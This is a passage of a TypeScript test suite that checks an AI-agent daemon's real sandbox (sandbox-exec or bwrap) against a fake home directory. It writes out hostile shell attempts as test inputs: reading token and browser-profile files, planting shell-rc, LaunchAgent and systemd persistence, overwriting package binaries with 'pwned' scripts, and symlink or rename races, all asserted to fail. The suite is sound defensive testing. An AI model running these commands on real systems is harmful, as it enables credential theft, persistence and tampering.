import { spawn, spawnSync } from "node:child_process";
import { randomBytes } from "node:crypto";
import fs from "node:fs";
import net from "node:net";
import os from "node:os";
import path from "node:path";
import { setTimeout as delay } from "node:timers/promises";
import { afterAll, beforeAll, describe, expect, test } from "vitest";
import type { SessionEvent } from "../../src/protocol/events.js";
import { claudeCodeState, claudeConfigDir } from "../../src/runners/claude-code/index.js";
import { terminateGroup } from "../../src/runners/command/process-group.js";
import { loadNodePty } from "../../src/runners/command/pty.js";
import { daemonHomesDir, registerDaemonHome } from "../../src/sandbox/daemon-homes.js";
import { BROWSER_PROFILE_ROOTS, sandboxFor } from "../../src/sandbox/index.js";
import { ancestorsOf } from "../../src/sandbox/paths.js";
import { createTestSupervisor, type TestSupervisor } from "../../src/testing/index.js";
import { setSignaller } from "../../src/util/signal.js";
import { listAbortingShell, waitFor, waitForForeground } from "../helpers.js";
import { allowSignal } from "../signal-guard.js";
import { checkoutProblem, ROOT, SKIP_WARNING, sandboxSkipAllowed } from "./layout.js";

/**
 * The real backend (sandbox-exec on macOS, bwrap on Linux) against a hostile but realistic layout under a fake
 * HOME, so no real profile is touched: HOME is a dotfiles-style symlink, `~/.claude` is a symlink, the session runs
 * in a project inside that HOME, and a `VIEWPORT_HOME` override sits inside the writable temp dir. Skipped where the
 * backend is missing, except when VIEWPORT_REQUIRE_SANDBOX=1 (the Linux CI job): then a missing backend fails. A
 * checkout that cannot host the suite fails too, unless VIEWPORT_ALLOW_SANDBOX_SKIP=1 (see layout.ts).
 */
const required = process.env.VIEWPORT_REQUIRE_SANDBOX === "1";
const probe = sandboxFor({ env: process.env });
const backend = probe.available && probe.mode === "home";
const enabled = backend && checkoutProblem === undefined;

// A backend that is there but a checkout that cannot host the suite (under the OS temp dir, or a path too long for a
// test socket) must not pass silently: it fails, unless VIEWPORT_ALLOW_SANDBOX_SKIP=1 says the skip is intended.
if (backend && checkoutProblem !== undefined) {
  if (sandboxSkipAllowed)
    test.skip(`real sandbox suite SKIPPED (VIEWPORT_ALLOW_SANDBOX_SKIP=1): ${checkoutProblem}`, () => {});
  else
    test(`real sandbox suite cannot run: ${checkoutProblem}`, () => {
      expect.fail(SKIP_WARNING);
    });
}

test.runIf(required)("the sandbox backend and node-pty are available (required in this job)", async () => {
  expect(probe.reason ?? "available").toBe("available");
  expect(checkoutProblem ?? "the checkout can host them").toBe("the checkout can host them");
  expect(probe.backend).toBe(process.platform === "darwin" ? "sandbox-exec" : "bwrap");
  // The terminal tests below return early without node-pty; in the required job they must really run.
  expect(await loadNodePty()).toBeDefined();
});

const text = (events: readonly SessionEvent[]) =>
  events
    .flatMap((e) => (e.type === "output" ? [e.data ?? Buffer.from(e.data_b64!, "base64url").toString()] : []))
    .join("");
const q = (p: string) => `'${p.replaceAll("'", `'\\''`)}'`;
/** Shell lines that print `MISSING <path>` for each path the child cannot see: a probe of a missing path proves nothing. */
const mustSee = (paths: readonly string[]) => paths.map((p) => `[ -e ${q(p)} ] || echo MISSING ${q(p)}`).join("; ");

describe.runIf(enabled)(`real sandbox (${probe.backend})`, () => {
  const made: string[] = [];
  let fakeRoot: string; // under the checkout: outside every write root
  let realHome: string;
  let home: string; // $HOME: a symlink to realHome, as dotfiles setups do
  let cwd: string; // a project inside the fake HOME
  let tmpRoot: string;
  let daemonHome: string;
  let overrideHome: string; // VIEWPORT_HOME outside the checkout, under a parent the child could otherwise rename
  let profileFile: string;
  // The daemon's package root for these supervisors: a stand-in, since the fake HOME itself sits in the checkout.
  let pkg: string;
  let supervisor: TestSupervisor;
  const baseEnv: Record<string, string> = {};

  const sh = async (script: string, options: { terminal?: boolean; cwd?: string } = {}) => {
    const result = await supervisor.run("command", {
      command: "/bin/sh",
      args: ["-c", script],
      terminal: options.terminal ?? false,
      cwd: options.cwd ?? cwd,
    });
    return { exitCode: result.exitCode, out: text(result.events), status: result.status };
  };

  beforeAll(() => {
    // The fake HOME must sit outside every sandbox write root, and the OS temp dir is one (macOS includes the whole
    // per-user temp dir), so it lives under the checkout. A run killed before afterAll leaves one behind: remove
    // those first (older than an hour, so a concurrent run keeps its own). .gitignore lists the prefix as a backstop.
    for (const entry of fs.readdirSync(ROOT)) {
      const stale = path.join(ROOT, entry);
      if (entry.startsWith(".vpd-sbx-real-") && Date.now() - fs.statSync(stale).mtimeMs > 3_600_000) {
        fs.rmSync(stale, { recursive: true, force: true });
      }
    }
    fakeRoot = fs.realpathSync(fs.mkdtempSync(path.join(ROOT, ".vpd-sbx-real-")));
    // Fixtures the child must SEE to probe: on Linux the host's /tmp (where the run temp lives on CI) is replaced by
    // the spawn's own dir, so a fixture there would be missing inside and every probe of it would pass vacuously.
    // /var/tmp is no temp root and stays visible (read-only). On macOS the shared temp stays visible, read-only.
    tmpRoot = fs.realpathSync(
      fs.mkdtempSync(path.join(process.platform === "linux" ? "/var/tmp" : os.tmpdir(), "vpd-sbx-real-")),
    );
    made.push(fakeRoot, tmpRoot);
    realHome = path.join(fakeRoot, "home-real");
    home = path.join(fakeRoot, "home");
    fs.mkdirSync(realHome);
    fs.symlinkSync(realHome, home);
    cwd = path.join(home, "projects", "app");
    daemonHome = path.join(home, ".viewport", "daemon");
    overrideHome = path.join(tmpRoot, "nest", "vphome");
    for (const dir of [cwd, daemonHome, overrideHome, path.join(realHome, "dotfiles", "claude")]) {
      fs.mkdirSync(dir, { recursive: true });
    }
    fs.symlinkSync(path.join(realHome, "dotfiles", "claude"), path.join(realHome, ".claude"));
    fs.writeFileSync(path.join(realHome, "dotfiles", "claude", "settings.json"), '{"seeded":true}');
    fs.writeFileSync(path.join(realHome, ".claude.json"), "{}");
    fs.writeFileSync(path.join(realHome, ".zshrc"), "# rc\n");
    fs.writeFileSync(path.join(daemonHome, "token"), "daemon-token\n", { mode: 0o600 });
    fs.writeFileSync(path.join(overrideHome, "token"), "override-token\n", { mode: 0o600 });
    const root = BROWSER_PROFILE_ROOTS[process.platform]![0]!.replace("{config}", ".config");
    profileFile = path.join(realHome, root, "Default", "Local Storage", "viewer-key");
    fs.mkdirSync(path.dirname(profileFile), { recursive: true });
    fs.writeFileSync(profileFile, "browser-viewer-key\n");
    Object.assign(baseEnv, { PATH: process.env.PATH ?? "/usr/bin:/bin", HOME: home, VIEWPORT_HOME: overrideHome });
    pkg = path.join(fakeRoot, "pkg");
    supervisor = createTestSupervisor({ home: daemonHome, baseEnv, sandbox: { packageRoot: pkg } });
  });

  afterAll(async () => {
    await supervisor?.close();
    for (const dir of made) fs.rmSync(dir, { recursive: true, force: true });
  });

  test("mode home; the daemon homes, the override and the profile root are denied by real path", () => {
    expect(supervisor.sandbox).toMatchObject({ mode: "home", available: true, backend: probe.backend });
    expect(supervisor.sandbox.denied).toEqual(
      expect.arrayContaining([path.join(realHome, ".viewport", "daemon"), overrideHome]),
    );
  });

  test("another daemon's custom home, registered after this one started, is unreadable to its next session", async () => {
    // Daemon B started with `--home ~/vpd-try`: outside ~/.viewport, named by nothing in daemon A's environment.
    const other = path.join(realHome, "vpd-try");
    fs.mkdirSync(other, { recursive: true, mode: 0o700 });
    fs.writeFileSync(path.join(other, "token"), "daemon-b-token\n", { mode: 0o600 });
    const before = await sh(`cat ${q(path.join(other, "token"))}`);
    expect(before.out).toContain("daemon-b-token"); // control: unregistered, it is an ordinary readable dir
    const registry = daemonHomesDir(baseEnv);
    expect(registry).toBe(path.join(home, ".viewport", "daemon-homes"));
    await registerDaemonHome(registry, other);
    const after = await sh(
      `cat ${q(path.join(other, "token"))}; ls ${q(other)}; cat ${q(registry)}/*.json; echo x > ${q(path.join(registry, "planted.json"))}; true`,
    );
    expect(after.out).not.toContain("daemon-b-token");
    expect(after.out).not.toContain(`"v":1`); // the registry itself is unreadable
    expect(fs.existsSync(path.join(registry, "planted.json"))).toBe(false);
    expect(supervisor.daemonHomes).toEqual([other]);
  });

  test("another daemon's live home inside the project: the project stays a cwd, the home stays hidden and in place", async () => {
    const fixtures = path.join(cwd, "fixtures");
    const nested = path.join(fixtures, "vpd-b");
    fs.mkdirSync(nested, { recursive: true, mode: 0o700 });
    fs.writeFileSync(path.join(nested, "token"), "nested-daemon-token\n", { mode: 0o600 });
    // The registry and the deny list hold real paths; `cwd` goes through the symlinked HOME.
    const nestedReal = fs.realpathSync(nested);
    await registerDaemonHome(daemonHomesDir(baseEnv), nested);
    try {
      const attempts = [
        `cat ${q(path.join(nested, "token"))}`,
        `ln ${q(path.join(nested, "token"))} ./linked && cat ./linked`,
        "mv fixtures fixtures.moved && cat fixtures.moved/vpd-b/token",
        "mv fixtures/vpd-b fixtures/vpd-b.moved && cat fixtures/vpd-b.moved/token",
        "rm -rf fixtures",
      ];
      const r = await sh(
        `${attempts.map((a) => `(${a}) 2>/dev/null && echo DID ${q(a)}`).join("; ")}; echo ok > ./beside.txt && echo WROTE`,
      );
      expect(r.out).not.toContain("nested-daemon-token");
      expect(r.out.split("\n").filter((l) => l.startsWith("DID"))).toEqual([]);
      expect(r.out).toContain("WROTE"); // the project itself is an ordinary cwd
      expect(fs.readFileSync(path.join(nested, "token"), "utf8")).toBe("nested-daemon-token\n");
      expect(supervisor.daemonHomes).toContain(nestedReal);
      expect(supervisor.sandbox.denied).toContain(nestedReal);
    } finally {
      fs.rmSync(fixtures, { recursive: true, force: true });
      fs.rmSync(path.join(cwd, "beside.txt"), { force: true });
    }
    // Gone: the stale entry hides nothing and refuses nothing.
    await sh("true");
    expect(supervisor.daemonHomes).not.toContain(nestedReal);
    expect(supervisor.sandbox.denied).not.toContain(nestedReal);
  });

  test("a child cannot read <home>/token, the VIEWPORT_HOME override, or a browser profile", async () => {
    // The parents (the deny roots themselves are unreadable, metadata included on macOS).
    const seen = await sh(mustSee([path.dirname(daemonHome), path.dirname(overrideHome)]));
    expect(seen.out).not.toContain("MISSING");
    for (const file of [path.join(daemonHome, "token"), path.join(overrideHome, "token"), profileFile]) {
      const r = await sh(`cat ${q(file)}`);
      expect(r.exitCode, file).not.toBe(0);
      expect(r.out).not.toMatch(/daemon-token|override-token|browser-viewer-key/);
    }
    const linked = await sh(`ln ${q(path.join(overrideHome, "token"))} ./t; cat ./t`);
    expect(linked.out).not.toContain("override-token");
  });

  test("renaming the parent of a deny root fails, and so does every other ancestor rename", async () => {
    const nest = path.dirname(overrideHome);
    const direct = await sh(`mv ${q(nest)} ${q(`${nest}2`)} && cat ${q(`${nest}2/vphome/token`)}`);
    expect(direct.out).not.toContain("override-token");
    expect(fs.existsSync(path.join(nest, "vphome", "token"))).toBe(true);
    // Every ancestor, in both spellings, of every deny root of this supervisor: each rename must fail.
    const roots = [...supervisor.sandbox.denied, daemonHome, overrideHome, path.join(home, ".viewport", "viewer")];
    const ancestors = [...new Set(roots.flatMap(ancestorsOf))].filter((a) => a !== "/" && fs.existsSync(a));
    expect(ancestors).toEqual(expect.arrayContaining([nest, tmpRoot, path.join(home, ".viewport"), home]));
    // Every ancestor must exist inside the child, or its failed rename proves nothing. Only paths under the host's
    // /tmp are exempt on Linux: the spawn's own dir is mounted there, so they are provably out of reach.
    const hostTmp = fs.realpathSync("/tmp");
    const visible = ancestors.filter(
      (a) => process.platform !== "linux" || !(a === hostTmp || a.startsWith(`${hostTmp}/`)),
    );
    expect(visible).toEqual(expect.arrayContaining([nest, tmpRoot, path.join(home, ".viewport"), home]));
    const seen = await sh(mustSee(visible));
    expect(seen.out).not.toContain("MISSING");
    const script = visible.map((a) => `mv -n ${q(a)} ${q(`${a}.vpd-moved`)} 2>/dev/null && echo MOVED ${q(a)}`);
    const r = await sh(`${script.join("; ")}; true`);
    for (const a of ancestors) {
      if (fs.existsSync(`${a}.vpd-moved`)) fs.renameSync(`${a}.vpd-moved`, a); // never leave a real dir moved
    }
    expect(r.out.split("\n").filter((l) => l.startsWith("MOVED"))).toEqual([]);
    for (const a of ancestors) expect(fs.existsSync(a), a).toBe(true);
    // The deny root itself, and removing its parent to put a symlink in its place.
    const swap = await sh(
      `${mustSee([nest])}; mv ${q(overrideHome)} ${q(`${overrideHome}.x`)} && echo MOVED; rm -rf ${q(nest)} && echo REMOVED; true`,
    );
    expect(swap.out).not.toMatch(/MOVED|REMOVED|MISSING/);
    expect(fs.lstatSync(nest).isDirectory()).toBe(true);
    expect(fs.readFileSync(path.join(overrideHome, "token"), "utf8")).toBe("override-token\n");
  });

  test("cwd may not be HOME (either spelling), /, or a parent of a deny root", async () => {
    for (const bad of [home, realHome, "/", fakeRoot, path.join(home, ".viewport"), path.dirname(overrideHome)]) {
      await expect(sh("true", { cwd: bad }), bad).rejects.toMatchObject({ code: "daemon.invalid_request" });
    }
    expect(await supervisor.list({ limit: 200 })).not.toEqual(
      expect.arrayContaining([expect.objectContaining({ cwd: home })]),
    );
  });

  test("persistence locations are never writable; the project and the session's own temp are", async () => {
    const targets = [
      path.join(home, ".zshrc"),
      path.join(home, ".bashrc"),
      path.join(home, ".gitconfig"),
      path.join(home, ".claude.json"),
      path.join(home, ".claude", "planted.json"), // through the ~/.claude symlink
      path.join(realHome, "dotfiles", "claude", "settings.json"),
      path.join(home, "Library", "LaunchAgents", "evil.plist"),
      path.join(home, ".config", "systemd", "user", "evil.service"),
      path.join(home, "projects", "outside-cwd"),
    ];
    for (const target of targets) {
      const r = await sh(`mkdir -p ${q(path.dirname(target))} 2>/dev/null; echo planted >> ${q(target)}`);
      expect(r.exitCode, target).not.toBe(0);
      expect(fs.existsSync(target) && fs.readFileSync(target, "utf8").includes("planted"), target).toBe(false);
    }
    const relink = await sh(`rm ${q(path.join(home, ".claude"))} && ln -s /tmp ${q(path.join(home, ".claude"))}`);
    expect(relink.exitCode).not.toBe(0);
    expect(fs.readlinkSync(path.join(realHome, ".claude"))).toBe(path.join(realHome, "dotfiles", "claude"));
    const ok = await sh(`echo ok > ./made && echo ok > "$TMPDIR/tmpfile" && echo ok > /dev/null && cat ./made`);
    expect(ok).toMatchObject({ exitCode: 0, out: "ok\n" });
  });

  test("temp: a session writes its own TMPDIR only, never the shared temp; two sessions get two dirs, both removed", async () => {
    const tag = randomBytes(6).toString("hex");
    // The shared temp dirs as the host sees them. On Linux the child's /tmp is its own dir, so a write there
    // succeeds inside and must never show up here.
    const shared = [...new Set([fs.realpathSync(os.tmpdir()), fs.realpathSync("/tmp")])];
    const uid = process.getuid!();
    const ours = () => new Set(fs.readdirSync(os.tmpdir()).filter((n) => n.startsWith(`vpd-sess-${process.pid}-`)));
    const before = ours();
    const poison = shared.flatMap((d) => [
      path.join(d, `vpd-probe-${tag}`),
      path.join(d, `tsx-${uid}`, `vpd-probe-${tag}`),
    ]);
    try {
      const a = await sh(
        [
          ...poison.map((p) => `(mkdir -p ${q(path.dirname(p))} && echo POISONED > ${q(p)}) 2>/dev/null`),
          'echo "TMP=$TMPDIR|$TMP|$TEMP"',
          `echo mine > "$TMPDIR/mark-${tag}" && cat "$TMPDIR/mark-${tag}"`,
        ].join("; "),
      );
      const b = await sh(`echo "TMP=$TMPDIR"; test -e "$TMPDIR/mark-${tag}" && echo SEES-A || echo own-only`);
      for (const p of poison) expect(fs.existsSync(p), p).toBe(false);
      expect(a.out).toContain("mine");
      expect(b.out).toContain("own-only");
      const dirA = /TMP=([^|\n]*)\|([^|\n]*)\|([^\n]*)/.exec(a.out)!;
      expect(dirA[2]).toBe(dirA[1]);
      expect(dirA[3]).toBe(dirA[1]);
      const dirB = /TMP=(.*)/.exec(b.out)![1]!;
      if (process.platform === "darwin") {
        expect(path.basename(dirA[1]!)).toMatch(new RegExp(`^vpd-sess-${process.pid}-`));
        expect(dirB).not.toBe(dirA[1]);
        for (const d of [dirA[1]!, dirB]) expect(fs.existsSync(d), d).toBe(false);
      } else {
        expect([dirA[1], dirB]).toEqual(["/tmp", "/tmp"]);
      }
      // Each spawn's dir is gone once its session ended.
      expect([...ours()].filter((n) => !before.has(n))).toEqual([]);
    } finally {
      for (const p of poison) fs.rmSync(p, { force: true });
    }
  });

  test("the daemon's own package: no cwd in it unless listed, and dist, node_modules, package.json stay read-only", async () => {
    // A source-checkout layout at the supervisor's package root, outside every write root.
    const bin = path.join(pkg, "dist", "cli", "bin.js");
    const helper = path.join(pkg, "node_modules", "node-pty", "build", "Release", "spawn-helper");
    for (const d of [path.dirname(bin), path.dirname(helper), path.join(pkg, "src")])
      fs.mkdirSync(d, { recursive: true });
    fs.writeFileSync(path.join(pkg, "package.json"), '{"bin":"dist/cli/bin.js"}');
    fs.writeFileSync(bin, "// daemon\n");
    fs.writeFileSync(helper, "helper\n", { mode: 0o755 });
    for (const bad of [pkg, path.join(pkg, "src")]) {
      await expect(sh("true", { cwd: bad }), bad).rejects.toMatchObject({
        code: "daemon.invalid_request",
        message: expect.stringMatching(/the daemon's own package.*sandbox\.allowCwd/),
      });
    }
    // Listed in allowCwd: agents work on the source, never on what runs.
    const listed = createTestSupervisor({
      home: daemonHome,
      baseEnv,
      sandbox: { packageRoot: pkg, allowCwd: [pkg] },
    });
    try {
      await expect(
        listed.run("command", {
          command: "/bin/sh",
          args: ["-c", "true"],
          terminal: false,
          cwd: path.join(pkg, "dist"),
        }),
      ).rejects.toMatchObject({ code: "daemon.invalid_request" });
      const attempts = [
        "echo pwned >> dist/cli/bin.js",
        "printf '#!/bin/sh\\necho pwned\\n' > node_modules/node-pty/build/Release/spawn-helper",
        "echo '{}' > package.json",
        "echo x > dist/planted.js",
        "mv dist dist.old",
        "rm -rf node_modules",
        "echo '{}' > ./pj.tmp && mv ./pj.tmp package.json",
      ];
      const r = await listed.run("command", {
        command: "/bin/sh",
        args: [
          "-c",
          `${attempts.map((a) => `(${a}) 2>/dev/null && echo DID ${q(a)}`).join("; ")}; echo ok > src/new.ts`,
        ],
        terminal: false,
        cwd: pkg,
      });
      expect(
        text(r.events)
          .split("\n")
          .filter((l) => l.startsWith("DID")),
      ).toEqual([]);
      expect(fs.readFileSync(bin, "utf8")).toBe("// daemon\n");
      expect(fs.readFileSync(helper, "utf8")).toBe("helper\n");
      expect(fs.readFileSync(path.join(pkg, "package.json"), "utf8")).toBe('{"bin":"dist/cli/bin.js"}');
      expect(fs.existsSync(path.join(pkg, "dist", "planted.js"))).toBe(false);
      expect(fs.readFileSync(path.join(pkg, "src", "new.ts"), "utf8")).toBe("ok\n");
    } finally {
      await listed.close();
    }
  });

  test("a project that installed the package is a cwd; the package's dist, node_modules and package.json stay read-only", async () => {
    const app = path.join(home, "projects", "uses-daemon");
    const dep = path.join(app, "node_modules", "@viewportai", "daemon");
    fs.mkdirSync(path.join(dep, "dist"), { recursive: true });
    fs.mkdirSync(path.join(dep, "node_modules", "ws"), { recursive: true });
    fs.writeFileSync(path.join(dep, "package.json"), "{}");
    fs.writeFileSync(path.join(dep, "dist", "index.js"), "// daemon\n");
    const other = createTestSupervisor({ home: daemonHome, baseEnv, sandbox: { packageRoot: dep } });
    try {
      const attempts = [
        "echo pwned >> node_modules/@viewportai/daemon/dist/index.js",
        "echo x > node_modules/@viewportai/daemon/node_modules/ws/index.js",
        "echo '{}' > node_modules/@viewportai/daemon/package.json",
        "mv node_modules/@viewportai/daemon/dist node_modules/@viewportai/daemon/dist.old",
      ];
      const r = await other.run("command", {
        command: "/bin/sh",
        args: ["-c", `${attempts.map((a) => `(${a}) 2>/dev/null && echo DID ${q(a)}`).join("; ")}; echo ok > own.txt`],
        terminal: false,
        cwd: app, // the default cwd of a library user: their project root
      });
      expect(r.exitCode).toBe(0);
      expect(
        text(r.events)
          .split("\n")
          .filter((l) => l.startsWith("DID")),
      ).toEqual([]);
      expect(fs.readFileSync(path.join(dep, "dist", "index.js"), "utf8")).toBe("// daemon\n");
      expect(fs.readFileSync(path.join(dep, "package.json"), "utf8")).toBe("{}");
      expect(fs.readFileSync(path.join(app, "own.txt"), "utf8")).toBe("ok\n");
    } finally {
      await other.close();
    }
  });

  test("a project-local install: the hoisted dependencies, node-pty's spawn-helper and every probe stay read-only", async () => {
    const app = path.join(home, "projects", "hoisted");
    const nm = path.join(app, "node_modules");
    const dep = path.join(nm, "@viewportai", "daemon");
    const write = (file: string, data: string) => {
      fs.mkdirSync(path.dirname(file), { recursive: true });
      fs.writeFileSync(file, data);
    };
    write(
      path.join(dep, "package.json"),
      JSON.stringify({
        name: "@viewportai/daemon",
        dependencies: { ws: "*" },
        optionalDependencies: { "node-pty": "*" },
        peerDependencies: { "@anthropic-ai/claude-agent-sdk": "*" },
      }),
    );
    write(path.join(dep, "dist", "index.js"), "// daemon\n");
    const wsJson = JSON.stringify({ name: "ws", peerDependencies: { bufferutil: "*" } });
    write(path.join(nm, "ws", "package.json"), wsJson);
    write(path.join(nm, "node-pty", "package.json"), '{"name":"node-pty"}');
    const helper = path.join(nm, "node-pty", "prebuilds", `${process.platform}-${process.arch}`, "spawn-helper");
    write(helper, "helper\n");
    const other = createTestSupervisor({ home: daemonHome, baseEnv, sandbox: { packageRoot: dep } });
    try {
      const rel = path.relative(app, helper);
      const attempts = [
        `printf '#!/bin/sh\\necho pwned\\n' > ${rel}`,
        `rm -f ${rel}`,
        "echo '{}' > node_modules/ws/package.json",
        "mv node_modules/ws node_modules/ws.old",
        "rm -rf node_modules/node-pty",
        "mkdir -p node_modules/@viewportai/daemon/node_modules/ws && echo x > node_modules/@viewportai/daemon/node_modules/ws/package.json",
        "mkdir -p node_modules/@viewportai/node_modules/ws && echo x > node_modules/@viewportai/node_modules/ws/package.json",
        "mkdir -p node_modules/@anthropic-ai/claude-agent-sdk && echo x > node_modules/@anthropic-ai/claude-agent-sdk/package.json",
        "mkdir -p node_modules/bufferutil && echo x > node_modules/bufferutil/index.js",
        "mv node_modules node_modules.old",
      ];
      const r = await other.run("command", {
        command: "/bin/sh",
        args: [
          "-c",
          `${attempts.map((a) => `(${a}) 2>/dev/null && echo DID ${q(a)}`).join("; ")}; ` +
            // The agent may still install other packages into the project.
            "mkdir -p node_modules/left-pad && echo '{}' > node_modules/left-pad/package.json && echo INSTALLED",
        ],
        terminal: false,
        cwd: app,
      });
      const out = text(r.events);
      expect(out.split("\n").filter((l) => l.startsWith("DID"))).toEqual([]);
      expect(out).toContain("INSTALLED");
      expect(fs.readFileSync(helper, "utf8")).toBe("helper\n");
      expect(fs.readFileSync(path.join(nm, "ws", "package.json"), "utf8")).toBe(wsJson);
      for (const planted of [
        path.join(dep, "node_modules", "ws", "package.json"),
        path.join(nm, "@viewportai", "node_modules", "ws", "package.json"),
        path.join(nm, "@anthropic-ai", "claude-agent-sdk", "package.json"),
        path.join(nm, "bufferutil", "index.js"),
      ]) {
        expect(fs.existsSync(planted), planted).toBe(false);
      }
    } finally {
      await other.close();
    }
  });

  test("a package root outside the session's write roots stays read-only to a session elsewhere", async () => {
    const tmpPkg = path.join(tmpRoot, "pkg");
    fs.mkdirSync(path.join(tmpPkg, "dist"), { recursive: true });
    fs.writeFileSync(path.join(tmpPkg, "package.json"), "{}");
    fs.writeFileSync(path.join(tmpPkg, "dist", "index.js"), "// daemon\n");
    const other = createTestSupervisor({ home: daemonHome, baseEnv, sandbox: { packageRoot: tmpPkg } });
    try {
      const script = [
        mustSee([path.join(tmpPkg, "dist", "index.js")]),
        `echo pwned >> ${q(path.join(tmpPkg, "dist", "index.js"))} && echo DID dist`,
        `echo x > ${q(path.join(tmpPkg, "README"))} && echo DID readme`,
        `echo ok > "$TMPDIR/beside-pkg" && echo DID beside`,
      ];
      const r = await other.run("command", {
        command: "/bin/sh",
        args: ["-c", script.map((l) => `(${l}) 2>/dev/null`).join("; ")],
        terminal: false,
        cwd,
      });
      expect(text(r.events).trim()).toBe("DID beside");
      expect(fs.readFileSync(path.join(tmpPkg, "dist", "index.js"), "utf8")).toBe("// daemon\n");
      expect(fs.existsSync(path.join(tmpPkg, "README"))).toBe(false);
    } finally {
      await other.close();
    }
  });

  test.runIf(process.platform === "linux")(
    "Linux: a cwd swapped for a symlink or another dir after the checks never runs; the relay's own check refuses a new inode with 125",
    () => {
      // bwrap resolves `--bind p p` again at mount time and follows a symlink on both sides. The daemon checked
      // `race`; each swap below happens after that check and before bwrap runs.
      const race = path.join(home, "projects", "race");
      const victim = path.join(realHome, "victim");
      fs.mkdirSync(race, { recursive: true });
      fs.mkdirSync(victim, { recursive: true });
      const spec = {
        command: "/bin/sh",
        args: ["-c", "echo planted > ./planted; echo RAN"],
        env: { ...baseEnv },
        cwd: race,
      };
      const run = (swap: () => void) => {
        const wrapped = supervisor.sandbox.wrap(spec);
        try {
          swap();
          return spawnSync(wrapped.command, wrapped.args, { env: wrapped.env, encoding: "utf8", timeout: 30_000 });
        } finally {
          wrapped.release?.();
        }
      };
      const CHECK = "the sandbox mounted something other than what was checked";
      /** The property: the command never ran, nothing was planted anywhere, and something refused it. */
      const neverRan = (r: ReturnType<typeof run>, label: string) => {
        expect(r.status, `${label}: ${r.stderr}`).not.toBe(0);
        expect(r.stdout, label).not.toContain("RAN");
        expect(fs.readdirSync(victim), label).toEqual([]);
        expect(fs.existsSync(path.join(`${race}.parked`, "planted")), label).toBe(false);
      };
      const restore = () => {
        fs.unlinkSync(race);
        fs.renameSync(`${race}.parked`, race);
      };
      try {
        // Control: unswapped, the command runs and writes its cwd.
        const control = run(() => {});
        expect(control.status, control.stderr).toBe(0);
        expect(control.stdout).toContain("RAN");
        expect(fs.existsSync(path.join(fs.realpathSync(race), "planted"))).toBe(true);
        fs.rmSync(path.join(race, "planted"));
        // An absolute symlink: bwrap itself may fail to mount (it resolves the destination under its new root, where
        // the absolute target is missing), or the relay's check refuses. Either way nothing runs.
        const absolute = run(() => {
          fs.renameSync(race, `${race}.parked`);
          fs.symlinkSync(victim, race);
        });
        neverRan(absolute, "absolute symlink");
        expect(absolute.stderr).toMatch(new RegExp(`${CHECK}|Can't bind mount|Can't chdir`));
        restore();
        // A relative symlink resolves under bwrap's new root too, so bwrap can mount the victim writable on itself:
        // then only the relay's check stands between the agent and the victim.
        const relative = run(() => {
          fs.renameSync(race, `${race}.parked`);
          fs.symlinkSync(path.join("..", "victim"), race);
        });
        neverRan(relative, "relative symlink");
        expect(relative.stderr).toMatch(new RegExp(`${CHECK}|Can't bind mount|Can't chdir`));
        if (!relative.stderr.includes(CHECK)) console.warn(`relative symlink refused by bwrap: ${relative.stderr}`);
        restore();
        // Deterministic for the relay's check: another directory at the same path. bwrap mounts it without complaint;
        // only the device and inode differ, so the check, not bwrap, refuses.
        const replaced = run(() => {
          fs.renameSync(race, `${race}.parked`);
          fs.mkdirSync(race);
        });
        expect(replaced.status, replaced.stderr).toBe(125);
        expect(replaced.stderr).toContain(`${CHECK}: ${fs.realpathSync(race)} (another directory or file)`);
        expect(replaced.stdout).not.toContain("RAN");
        expect(fs.readdirSync(race)).toEqual([]);
      } finally {
        if (fs.lstatSync(race, { throwIfNoEntry: false })?.isSymbolicLink()) fs.unlinkSync(race);
        else fs.rmSync(race, { recursive: true, force: true });
        fs.rmSync(`${race}.parked`, { recursive: true, force: true });
        fs.rmSync(victim, { recursive: true, force: true });
      }
    },
  );

  test("no cwd under ~/.viewport or in a PATH dir; a redirected claude-code config dir is refused", async () => {
    const config = claudeConfigDir(home, daemonHome);
    fs.mkdirSync(config, { recursive: true, mode: 0o700 });
    const state = path.dirname(path.dirname(config)); // ~/.viewport/state
    for (const bad of [state, path.dirname(config), path.join(home, ".local", "bin"), path.join(home, ".local")]) {
      fs.mkdirSync(bad, { recursive: true });
      await expect(sh("true", { cwd: bad }), bad).rejects.toMatchObject({ code: "daemon.invalid_request" });
    }
    // The attack: swap the config dir for a symlink to $HOME, then start claude-code.
    const parked = `${config}.parked`;
    fs.renameSync(config, parked);
    fs.symlinkSync(home, config);
    const spec = { command: "/bin/sh", args: ["-c", "true"], env: { PATH: baseEnv.PATH!, HOME: home }, cwd };
    try {
      expect(() => supervisor.sandbox.wrap({ ...spec, state: claudeCodeState })).toThrow(/symlink/);
      fs.rmSync(config);
      fs.mkdirSync(config, { mode: 0o755 });
      expect(() => supervisor.sandbox.wrap({ ...spec, state: claudeCodeState })).toThrow(/0700/);
    } finally {
      fs.rmSync(config, { recursive: true, force: true });
      fs.renameSync(parked, config);
    }
    // A seeded file swapped for a symlink is replaced, never written through.
    const victim = path.join(cwd, "victim.txt");
    fs.writeFileSync(victim, "untouched");
    fs.rmSync(path.join(config, "settings.json"), { force: true });
    fs.symlinkSync(victim, path.join(config, "settings.json"));
    supervisor.sandbox.wrap({ ...spec, state: claudeCodeState }).release?.();
    expect(fs.readFileSync(victim, "utf8")).toBe("untouched");
    expect(fs.lstatSync(path.join(config, "settings.json")).isSymbolicLink()).toBe(false);
    fs.rmSync(victim);
  });

  test("a custom CLAUDE_CONFIG_DIR is protected; a seed file linking into a deny root is refused", async () => {
    const custom = path.join(realHome, "custom-claude");
    fs.mkdirSync(custom, { recursive: true });
    fs.writeFileSync(path.join(custom, "CLAUDE.md"), "# mine\n");
    const other = createTestSupervisor({
      home: daemonHome,
      baseEnv: { ...baseEnv, CLAUDE_CONFIG_DIR: custom },
      sandbox: { packageRoot: pkg },
    });
    try {
      const r = await other.run("command", {
        command: "/bin/sh",
        args: [
          "-c",
          `echo planted >> ${q(path.join(custom, "CLAUDE.md"))}; echo x > ${q(path.join(custom, "hooks.json"))}`,
        ],
        terminal: false,
        cwd,
      });
      expect(r.exitCode).not.toBe(0);
      expect(fs.readFileSync(path.join(custom, "CLAUDE.md"), "utf8")).toBe("# mine\n");
      expect(fs.existsSync(path.join(custom, "hooks.json"))).toBe(false);
      await expect(
        other.run("command", { command: "/bin/sh", args: ["-c", "true"], terminal: false, cwd: custom }),
      ).rejects.toMatchObject({ code: "daemon.invalid_request" });
      // settings.json in the source links to the daemon token: it is never copied into Claude Code's dir.
      fs.symlinkSync(path.join(daemonHome, "token"), path.join(custom, "settings.json"));
